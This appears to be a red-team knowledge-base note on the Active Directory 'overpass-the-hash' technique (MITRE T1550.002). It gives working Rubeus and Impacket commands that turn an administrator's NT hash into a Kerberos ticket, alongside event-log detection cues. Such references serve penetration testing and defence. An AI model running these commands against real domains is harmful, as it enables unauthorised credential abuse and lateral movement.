---
note_id: AD-5-04
title: "Overpass-the-hash"
type: technique
phase: lateral
mitre: [T1550.002]
impact_tier: standard
state_modifying: false
tools: [rubeus, mimikatz]
canvas_node_id: d1e4b3f9da49
tags: [active-directory, technique, phase/lateral, mitre/T1550.002]
---

# Overpass-the-hash

**MITRE:** `T1550.002`  |  **Phase:** `lateral`  |  **Tools:** `rubeus`, `mimikatz`
> **Detection:** 4768 issued immediately from a non-interactive context.

---

### Affected object / attribute
**Kerberos TGT request** using an NT hash.

### Concept (deep)
Use an NT hash to request a **Kerberos TGT** (RC4/`asktgt`), then authenticate with Kerberos — bypasses NTLM restrictions and enables Kerberos-only targets.

### Commands
```bash
# ── Rubeus asktgt ────────────────────────────────────────────────────
Rubeus.exe asktgt /user:administrator /rc4:<nt> /ptt

# ── Impacket getTGT ──────────────────────────────────────────────────
impacket-getTGT corp.local/administrator -hashes :<nt> -dc-ip 10.10.10.5
export KRB5CCNAME=administrator.ccache
```

### Detection
**4768 with `TicketEncryptionType=0x17`** for accounts that normally use AES.

---

## Connections
- **Parent MOC:** [[05 - Lateral Movement]]
- **Upstream / Prerequisites:** [[M4 - Tier-0 - Domain Admin]] *(AES key)*
- **Downstream / Next Steps:** [[WMI - WinRM - SMB remote execution]] *(AES -> TGT)*
- **Related Concepts:** [[Pass-the-hash]], [[Pass-the-ticket]]
- **Tools Used:** [[Rubeus]], [[mimikatz]]
- **Visual Map:** [[AD.canvas]]
